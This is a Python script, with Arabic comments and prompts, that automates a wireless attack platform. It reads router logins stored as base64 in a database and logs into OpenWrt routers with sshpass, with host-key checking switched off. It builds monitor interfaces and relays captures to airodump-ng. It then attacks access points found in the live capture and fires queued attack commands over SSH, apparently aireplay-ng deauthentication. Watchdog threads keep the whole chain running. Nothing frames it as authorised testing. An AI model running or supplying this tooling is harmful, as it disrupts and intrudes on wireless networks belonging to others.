#!/usr/bin/env python3
import subprocess
import os
import sys
import glob
import time
import sqlite3
import base64
import threading

BASE_DIR = "/home/kali/534C_v2"
sys.path.append(os.path.join(BASE_DIR, 'v2_core'))
sys.path.append(os.path.join(BASE_DIR, 'v2_modules'))

import v2_client_check
import v2_interface_builder
import v2_verify_status
import v2_tunnel_manager
import v2_trap_guardian

def get_latest_live_csv_file(target_dir):
    search_pattern = os.path.join(target_dir, "radar_v2_2G-*.csv")
    csv_files = glob.glob(search_pattern)
    if not csv_files: return None
    return max(csv_files, key=os.path.getmtime)

def airserv_watchdog_thread(ssh_exec, target_channel, mon_listen, target_port):
    """[🔷 متحسس منفذ الأيرسيرف البعيد]: فحص عتادي صارم للبورت؛ فلو اختفى المستمع يعيد بث السيرفر فوراً"""
    while True:
        try:
            res = subprocess.run(f"{ssh_exec} \"netstat -an | grep ':{target_port}' | grep -i 'listen'\"", shell=True, stdout=subprocess.PIPE, text=True)
            if len(res.stdout.strip()) == 0:
                subprocess.run(f"{ssh_exec} \"killall airserv-ng 2>/dev/null; pkill -f airserv_loop 2>/dev/null\"", shell=True, stdout=subprocess.DEVNULL)
                airserv_cmd = f"nohup airserv-ng -p {target_port} -c {target_channel} -d {mon_listen} >/dev/null 2>&1 &"
                subprocess.run(f"{ssh_exec} \"{airserv_cmd}\"", shell=True, stdout=subprocess.DEVNULL)
        except: pass
        time.sleep(2)

def airodump_watchdog_thread(ip, target_port, output_prefix, alias):
    """[🔷 حارس رادار كالي الأوتوماتيكي]: إعادة بعث نافذة الأيردومب القياسية فوراً لو انغلقت طارئاً"""
    airodump_direct_cmd = f"echo kali | sudo -S airodump-ng {ip}:{target_port} --write {output_prefix} --output-format csv"
    while True:
        try:
            chk = subprocess.run(f"pgrep -f 'airodump-ng {ip}:{target_port}'", shell=True, stdout=subprocess.PIPE)
            if chk.returncode != 0:
                launch_cmd = f"terminator --title='📡 [إحياء تلقائي] رادار القراءة V2.0.1: {alias}' -e 'bash -c \"{airodump_direct_cmd}; exec zsh\"' &"
                subprocess.run(launch_cmd, shell=True)
        except: pass
        time.sleep(2)

def radar_ammo_refresher_thread(ip, target_port, output_prefix, alias, ssh_exec):
    """إنعاش البفر المجدول وسحق الباندويث بالمايكروتك كل 90 ثانية"""
    airodump_direct_cmd = f"echo kali | sudo -S airodump-ng {ip}:{target_port} --write {output_prefix} --output-format csv"
    while True:
        time.sleep(90)
        try:
            chk_pid = subprocess.run(f"pgrep -f 'airodump-ng {ip}:{target_port}'", shell=True, stdout=subprocess.PIPE, text=True)
            pids = chk_pid.stdout.strip().split()
            for pid in pids:
                if pid: subprocess.run(f"kill -9 {pid}", shell=True, stdout=subprocess.DEVNULL)
            res_serv = subprocess.run(f"{ssh_exec} \"netstat -an | grep ':{target_port}' | grep -i 'listen'\"", shell=True, stdout=subprocess.PIPE, text=True)
            if len(res_serv.stdout.strip()) > 0:
                launch_cmd = f"terminator --title='📡 [تجديد الذخيرة V2.0.1] رادار: {alias}' -e 'bash -c \"{airodump_direct_cmd}; exec zsh\"' &"
                subprocess.run(launch_cmd, shell=True)
        except: pass

def auto_attack_sender_thread(target_dir, ssh_exec):
    """[🔷 محرك القذف العزل المدمج]: الفحص فائق السرعة لقضم الطابور وضخ الأوامر الصافية عبر الـ SSH الموازي للخلفية"""
    queue_file = os.path.join(target_dir, "attack_queue.sh")
    executed_lines = set()
    
    if not os.path.exists(queue_file):
        try:
            with open(queue_file, "w", encoding="utf-8") as f:
                f.write("#!/bin/bash\n# [طابور القذائف الجراحية القياسية المباشرة V2.0.1]\n\n")
            os.chmod(queue_file, 0o755)
        except: pass

    print(f"\n\033[38;5;150m [✔️] محرك القذف العزل المدمج التقط السكربت الموازن للجهاز! قفل الأهداف جراحياً...\033[0m\n")
    
    while True:
        if os.path.exists(queue_file):
            try:
                with open(queue_file, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        line = line.strip()
                        if not line or line.startswith("#") or line.startswith("!"): continue
                        if line not in executed_lines:
                            executed_lines.add(line)
                            
                            clean_cmd = line.split("#")[0].strip()
                            ssid_note = line.split("#")[1].strip() if "#" in line else "[Target AP]"
                            
                            print(f"\033[38;5;150m [🎯 قذف جراحي موجه للمحطة]: {ssid_note} \033[0m")
                            print(f"\033[38;5;244m      └──> [حقن SSH موازي عتادي]: {clean_cmd}\033[0m")
                            
                            # الإطلاق الموازي المستقل للأوامر الصافية المطلوبة بالـ Popen المعزول وبصورة فورية
                            subprocess.Popen(f"{ssh_exec} \"{clean_cmd}\"", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, close_fds=True)
            except: pass
        time.sleep(0.05) # سرعة قضم خاطفة جداً لضمان الفورية المطلقة للضرب

def start_v2_trap(ip, user, password, alias, mode, target_radio):
    G_SOFT = "\033[38;5;150m"; R_SOFT = "\033[38;5;167m"; D_GRAY = "\033[38;5;244m"; RESET = "\033[0m"
    clean_alias = str(alias).strip().replace(" ", "_")
    
    target_dir = os.path.join(BASE_DIR, clean_alias)
    os.makedirs(target_dir, exist_ok=True)
    
    output_prefix = os.path.join(target_dir, "radar_v2_2G")
    
    ssh_exec = f"sshpass -p '{password}' ssh -o StrictHostKeyChecking=no -o WarnWeakCrypto=no {user}@{ip}"
    target_port = 777 if str(mode).upper() == "5G" else 666
    
    print(G_SOFT + f"\n📡 [ أتمتة وإقلاع ذاتي للنسخة V2.0.1 - حارس ومتحسس المنفذ مستعد للأبد ]" + RESET)
    print(D_GRAY + "━"*75 + RESET)

    ch_input = input(G_SOFT + "🔢 أدخل القناة المستهدفة لتثبيت الرادار والعمليات عليها (مثال: 1): " + RESET).strip()
    target_channel = ch_input if ch_input.isdigit() else "1"
    
    # التثبيت الاستباقي المنضبط للقناة عتادياً بالـ UCI وعمل الـ wifi reload
    print(D_GRAY + f" [*] جاري تهيئة الراديو وتثبيته عتادياً على القناة المستهدفة [{target_channel}]..." + RESET)
    subprocess.run(f"{ssh_exec} \"uci set wireless.{target_radio}.channel='{target_channel}'; uci commit wireless; wifi reload 2>/dev/null\"", shell=True, stdout=subprocess.DEVNULL)
    time.sleep(8)
        
    mon_listen = "phy0-mon0"
    mon_attack = "phy0-mon1"
    
    v2_interface_builder.build_monitor_interfaces(ssh_exec, target_radio, target_channel, mon_listen, mon_attack)
    time.sleep(6)
    
    if not v2_verify_status.verify_monitors(ssh_exec, mon_listen, mon_attack):
        print(f"{R_SOFT}❌ خطأ عتادي حرج: عجز المعالج عن استقرار كروت المراقبة!{RESET}"); return
    print("  └── [✔️] موديول التحقق يؤكد تشييد واستقرار كروت المراقبة بنجاح 100%.")

    v2_tunnel_manager.open_airserv_tunnel(ssh_exec, target_channel, mon_listen, target_port)

    # تشغيل خيوط الحراسة الـ Watchdogs لحماية واستدامة الأنفاق ورادارات كالي من الموت
    t_serv = threading.Thread(target=airserv_watchdog_thread, args=(ssh_exec, target_channel, mon_listen, target_port))
    t_serv.daemon = True; t_serv.start()
    
    t_dump = threading.Thread(target=airodump_watchdog_thread, args=(ip, target_port, output_prefix, alias))
    t_dump.daemon = True; t_dump.start()

    t_ammo = threading.Thread(target=radar_ammo_refresher_thread, args=(ip, target_port, output_prefix, alias, ssh_exec))
    t_ammo.daemon = True; t_ammo.start()

    # إطلاق خيط القذف المستقل ليلتزم بـالمجلد الديناميكي المعزول
    t_sender = threading.Thread(target=auto_attack_sender_thread, args=(target_dir, ssh_exec))
    t_sender.daemon = True; t_sender.start()

    airodump_direct_cmd = f"echo kali | sudo -S airodump-ng {ip}:{target_port} --write {output_prefix} --output-format csv"
    launch_cmd = f"terminator --title='📡 رادار القراءة والأهداف V2.0.1 - الجهاز: {alias}' -e 'bash -c \"{airodump_direct_cmd}; exec zsh\"' &"
    subprocess.run(launch_cmd, shell=True)
    
    print(G_SOFT + f" [🚀] الأتمتة الكلية المحمية V2.0.1 مشتعلة! ملاحقة الماكات وتجديد النوافذ تلقائياً..." + RESET)
    print(R_SOFT + " 🔥 اضغط Ctrl+C يدوياً بداخل هذا التيرمنال للانسحاب وتطهير معالج الأكسس بالكامل.\n" + RESET)

    attacked_pairs = set()
    attacked_bssids_general = set()
    discovered_aps = {}
    
    try:
        while True:
            live_csv_path = get_latest_live_csv_file(target_dir)
            if live_csv_path and os.path.exists(live_csv_path):
                v2_trap_guardian.process_live_csv_and_attack(live_csv_path, target_channel, mon_attack, ssh_exec, attacked_pairs, attacked_bssids_general, discovered_aps)
            
            sys.stdout.write(f"\r\033[38;5;244m ⚙️  الأوتوماتيك V2.0.1 يلاحق: ({os.path.basename(live_csv_path) if live_csv_path else 'Waiting...'}) | الأهداف المجلودة جراحياً: ({len(attacked_pairs)})\033[0m")
            sys.stdout.flush()
            time.sleep(0.05) # سرعة فحص فائقة جداً (0.05 ثانية) لضمان الفورية المطلقة
    except KeyboardInterrupt:
        print(R_SOFT + f"\n[💡] تم إنهاء الغزوة؛ جاري سحب الأوامر أوتوماتيكياً وتطهير معالج العتاد..." + RESET)
    finally:
        subprocess.run(f"{ssh_exec} \"killall aireplay-ng 2>/dev/null; killall airserv-ng 2>/dev/null; pkill -f airserv_loop 2>/dev/null\"", shell=True, stdout=subprocess.DEVNULL)

if __name__ == "__main__":
    db_p = "/home/kali/534C/routers_system.db"
    if not os.path.exists(db_p): print("[-] قاعدة البيانات مفقودة."); sys.exit(1)
    conn = sqlite3.connect(db_p); cur = conn.cursor()
    cur.execute("SELECT id, alias, ip, username, password FROM routers"); rows = cur.fetchall(); conn.close()
    
    print("="*85)
    for r in rows:
        print(f" [{r[0]}] جهاز: {r[1]:<15} | الآيبي: {r[2]:<15}")
    print("="*85)
    
    rid = input("\033[38;5;150m 🔢 أدخل ID الجهاز المستهدف لبدء الغزوة الأوتوماتيكية الحساسة V2.0.1: \033[0m").strip()
    target_row = None
    for r in rows:
        if str(r[0]) == rid:
            target_row = r; break
            
    if not target_row: print("[-] جهاز بهذا المعرف غير موجود بقاعدة البيانات."); sys.exit(1)
    
    r_id, alias, ip, user, enc_pass = target_row
    password = base64.b64decode(enc_pass.encode()).decode()
    
    print(" 1. تردد 2.4GHz (2G)\n 2. تردد 5GHz (5G)")
    freq_ch = input("\033[38;5;150m 📡 اختر التردد المستهدف للبناء العتادي والتلقائي: \033[0m").strip()
    mode = "5G" if freq_ch == "2" else "2G"
    
    target_radio = "radio1" if mode == "5G" else "radio0"
    start_v2_trap(ip, user, password, alias, mode, target_radio)
